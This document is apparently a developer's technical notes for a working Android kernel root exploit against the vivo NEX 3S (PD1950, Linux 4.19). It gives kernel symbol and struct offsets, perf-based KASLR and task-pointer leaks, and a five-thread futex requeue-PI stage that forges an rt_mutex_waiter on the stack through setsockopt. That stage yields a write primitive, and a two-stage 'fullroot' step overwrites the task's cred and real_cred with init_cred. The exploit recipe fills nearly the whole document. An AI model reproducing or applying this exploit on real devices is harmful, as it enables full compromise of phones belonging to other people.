# PD1950 technical notes

## 1. Target identity

```text
vivo NEX 3S / V1950A / PD1950
Android 10 / SDK 29
Linux 4.19.81-perf+ #1 SMP PREEMPT Mon Apr 28 00:30:56 CST 2025 aarch64
clang 8.0.12
firmware PD1950_A_7.9.35
VA_BITS=39, VMAP_STACK, RANDOMIZE_BASE, PAN/UAO
security.perf_harden=1 at boot (must be set to 0 for the exploit)
```

The image base used for static nominal addresses is:

```text
KIMAGE_NOMINAL = 0xffffff8008080000
runtime_text   = KIMAGE_NOMINAL + slide
```

`security.perf_harden=0` is an Android 10 framework property change available
from adb shell uid 2000. It enables unprivileged `perf_event_open` and is not a
kernel vulnerability.

## 2. PD1950 constants

Offsets relative to the kernel image:

| Symbol | Nominal offset | Notes |
|---|---:|---|
| `init_cred` | `0x23b6d30` | recovered from cred pointers / capabilities / cross-checked |
| real `init_task` | `0x239e900` | `swapper` comm at `+0x7a0`; `cred/real_cred` relocations |
| `init_thread_union` | `0x2380000` | |
| `sysctl_perf_event_paranoid` | `0x238e284` | |
| `randomize_va_space` | `0x238e398` | |
| `do_futex` | `0x15fe48` | |
| `do_ip_setsockopt` | `0x12cc338` | |
| `rt_mutex_adjust_prio_chain` | `0x109e50` | HB retry loop observed at `+0x238/+0x244` |
| `rb_erase_cached` | `0x14d8dd0` | |
| `prepare_creds` | `0xacb68` | x23 current anchor window |

Task structure offsets used:

| Field | Offset |
|---|---:|
| `prio` | `0xa4` |
| `cred` | `0x618` |
| `comm` | `0x7a0` |
| `real_cred` | `0x7d0` |
| `pi_lock` | `0x884` |
| `pi_waiters` | `0x890` |
| `pi_blocked_on` | `0x8a8` |

`__arm64_sys_getuid` reads `current->cred` from `[sp_el0_task + 0x618]` and
then reads `cred->uid` at `+0x4`. `__arm64_sys_geteuid` uses the same cred
pointer and reads `cred->euid` at `+0x14`.

## 3. `rt_mutex_waiter` and stack geometry

PD1950 `struct rt_mutex_waiter` is 0x50 bytes:

```text
0x00 tree_entry.rb_parent_color
0x08 tree_entry.rb_right
0x10 tree_entry.rb_left
0x18 pi_tree_entry
0x30 task
0x38 lock
0x40 prio
0x48 deadline
```

`do_futex` disassembly:

```text
15fe48 stp x28,x27,[sp,#-0x60]!
...
15fe5c stp x29,x30,[sp,#0x50]
15fe60 add x29,sp,#0x50
15fe64 sub sp,sp,#0x1a0
15fe8c add x28,sp,#0xe0        ; inline waiter = final sp + 0xe0
```

Stackprobe on PD1950 measured:

```text
do_futex:           fp_depth 0x210, sp_depth 0x400
do_ip_setsockopt:   fp_depth 0x240, sp_depth 0x3c0 (all samples)
```

`do_ip_setsockopt`:

```text
12cc338 sub sp,sp,#0x190
12cc354 add x29,sp,#0x180
12cc5cc mov w2,#0x108
12cc5d0 add x0,sp,#0x20
12cc5e0 bl __arch_copy_from_user
12cc5e8 ldrh w8,[sp,#0x28]    ; buf+0x08 group family
12cc5f4 ldrh w8,[sp,#0xa8]    ; buf+0x88 source family
```

The VMAP stack is a 16 KiB block. With address depth measured from top:

```text
WAITER_DEPTH = 0x400 - 0xe0 = 0x320
STAMP_DEPTH  = 0x3c0 - 0x20 = 0x3a0
delta        = 0x3a0 - 0x320 = 0x80

W = stack_base + 0x4000 - 0x320 = stack_base + 0x3ce0
```

PD1950 stamp field offsets inside the user `buf`:

```text
pc/value   0x80
right/target 0x88
left       0x90
task       0xb0
lock       0xb8
prio       0xc0
deadline   0xc8
```

## 4. Runtime discovery

### 4.1 KASLR

A software perf event (`PERF_COUNT_SW_CPU_CLOCK`, `exclude_user=1`) samples
the native syscall dispatcher. Votes for the PD1950 dispatcher offsets
`0x61068`, `0x610b4`, `0x610a8`, `0x610e0`, `0x61110` produce the slide.
For example:

```text
slide=0x18e1800000  text=0xffffff98e9880000
```

### 4.2 Current task

The alioth `__schedule` `x25/x20` leak is not valid for PD1950 (its registers
in the sampled window can point into the kernel image). The working leak is a
perf sample of `x23` in `prepare_creds`:

```text
target nominal prepare_creds = 0xacb68
+0x34: mrs x23, sp_el0        ; x23 = current task
+0x38: ldr x22, [x23,#0x618]  ; x22 = current->cred
x23 remains current until epilogue (+0x144)
```

`leak_current_anchor()` samples only `x23`, drives repeated failing
`setuid(12345)+gettid` syscalls, filters runtime IP to
`[prepare_creds+0x34, +0x124)`, and requires at least 3 votes.

### 4.3 W stack base

The W thread runs its own perf event with `exclude_user=1`, samples `x31`,
and takes the majority of `sp & ~0x3fff`. The real VMAP stack block wins;
rare samples in another task's stack are rejected by majority. HB perf then
confirmed the waiter pointer `x25` equals `stack_base+0x3ce0`.

## 5. Five-thread stage and the raw stamp

The stage follows the alioth `gl12.c` choreography:

- W owns `Bf` and `M2`, waits requeued on `L2→L`, then returns from timeout.
- T1 owns `L` and blocks on `M1`; T2 owns `M1` and times out on `M2`.
- Main's first `CMP_REQUEUE_PI` returns `-EDEADLK`; second returns `1`.
- The vulnerable `remove_waiter()` clears the wrong task's
  `pi_blocked_on`, leaving W's waiter pointer dangling on W's stack.
- W calls `setsockopt(IPPROTO_IP, MCAST_BLOCK_SOURCE, buf, 0x108)` once.
- H_B calls `lock_pi(Bf)` to drive `rt_mutex_adjust_prio_chain`.

Critical rule: **after the stamping syscall returns, W must make no further
syscall**. Calling logging/mark/printf from W overwrites its kernel stack and
the forged waiter. Flags communicated to main must be user-space atomics only.

PD1950's `STAMP_DEPTH-WAITER_DEPTH=0x80` causes `W_RIGHT` to land at
`buf+0x88`, the same location as the second `AF_INET` family check. The kernel
copies all 0x108 bytes first and only then validates family fields, so
setsockopt returns `-99 (EADDRNOTAVAIL)` after the copy. That return value is
expected; the raw copy has already landed on W's stack.

## 6. Fake lock

The stock alioth fake lock at `stack_base+0x100` is not reliably zero on
PD1950 and causes `qspin_trylock` to retry forever. Owner-nonzero layouts
(`W+0x18`) reset on HB consumption.

The working fake `rt_mutex` is inside the freshly zeroed stamp buffer:

```text
fake_lock = stack_base + 0x3c80 = W - 0x60
```

The raw `memset(buf,0,0x108)` and copy zero this 0x20-byte area; it does not
overlap waiter fields and W makes no syscall after stamping. Owner is NULL.
`waiter.task` remains real `init_task`, already TASK_RUNNING, so the owner-null
exit wake is harmless.

HB perf before/after this fix showed the decisive register evidence:

```text
x25 = W         = stack_base+0x3ce0
x21 = fake_lock = stack_base+0x3c80
```

Before the fix, `x21` was still the original lock and `rt_mutex_adjust_prio_chain`
spun at `+0x238/+0x244` because the stamp was being overwritten or the fake
lock was not zero.

## 7. Write primitive on PD1950

The effective `rb_erase_cached` shape is:

```text
waiter.rb_parent_color = V       (value / valid writable pointer)
waiter.rb_right        = X       (target address)
waiter.rb_left         = 0

*(X)      = V
*(V + 8)  = X    (collateral store)
```

Observed on PD1950:

1. Zero-write shape used `V = main->comm - 8`, `X = 0` in the
   `parent_color/right/left` wording:
   `parent_color=target-8, rb_right=0, rb_left=0` produced `*(target)=0`.
   `zerocomm` left the process alive and comm became eight zero bytes.
2. Nonzero pointer write `writetest` used `V=W_stack_address`, `X=main->comm`.
   comm raw bytes became the little-endian form of V:
   `60 3c e1 27 80 ff ff ff`.
3. `initptr` used `V=&init_cred`, `X=main->comm`; comm became the
   `init_cred` pointer bytes and the process survived, proving the collateral
   write at `init_cred+8` was tolerated.

## 8. `fullroot`: two consistent stages

Mode `fullroot` / `g_probe=45`:

1. Anchor current task `g_cur` and `init_cred`.
2. Stage 1:
   ```text
   run_stage(g_text+OFF_INIT_CRED, g_cur+TASK_REAL_CRED)
   ```
   After this, external `/proc/<pid>/status` shows real uid 0, full caps and
   `u:r:kernel:s0`, while `getuid/geteuid` can still return 2000 because
   `task->cred` is not changed yet.
3. Stage 2 retries up to three times because a stage may return without its
   rb_erase write taking effect:
   ```text
   run_stage(g_text+OFF_INIT_CRED, g_cur+TASK_CRED)
   if (syscall(SYS_geteuid)==0) success
   ```
   Each stage uses a fresh `struct fset`/futex word group.
4. On success, `getuid()==0 && geteuid()==0`. Main sets its own thread name with:
   ```c
   prctl(PR_SET_NAME, "R0_0");
   for (;;) pause();
   ```
   This thread name is readable externally as `/proc/<pid>/comm`, even though
   the new kernel-domain cred cannot write `gl12.out`/`gl12.log` under
   SELinux.

The collateral write to `init_cred+8` corrupts its gid/suid fields. That is why
`/proc/status` Gid and the saved uid slot can look abnormal. Real, effective
and filesystem uid are 0 and the full permitted/effective/bounding capability
sets are intact; `getuid()` and `geteuid()` both returned 0 in the successful
process.

## 9. Diagnostics and regression oracles

| `g_probe` / argv | Purpose |
|---|---|
| `zerocomm` 35 | zero-write oracle on `main->comm` |
| `writetest` 39 | nonzero pointer write to `main->comm` |
| `initptr` 40 | writes `&init_cred` into comm, checks writable value |
| `spinreal` 43 | only writes `main->real_cred`, stays in userspace |
| `fastcred` 42 | writes `main->cred`, then immediate getuid/geteuid |
| `schedw` 34 | invokes `sched_setscheduler(W)` and samples HB IP/LR/regs |
| `pdcred` 32 | original HB path toward credential write |
| `fullroot` 45 | final two-stage root |

HB perf is attached to H_B's tid before go:

```text
PERF_COUNT_SW_CPU_CLOCK
sample_period=30
sample_type=PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR
sample_regs_intr = x21 | x25 | x30
exclude_user=1
```

The historical failure logs and full investigation trail are in
`docs/DEVLOG.md`.

## 10. Related CVE-2026-143204 effort

The companion UAR work achieved kernel-domain root via
`install_exec_creds(init_cred)` and a fake-shell euid0 path on the same phone.
It was used to cross-check PD1950 symbol addresses and map SELinux limitations
(`/proc/kcore`, `/dev/mem`, tracefs, BPF, panic sysctls), but it is not called
by this binary. The final `fullroot` path is self-contained GhostLock.
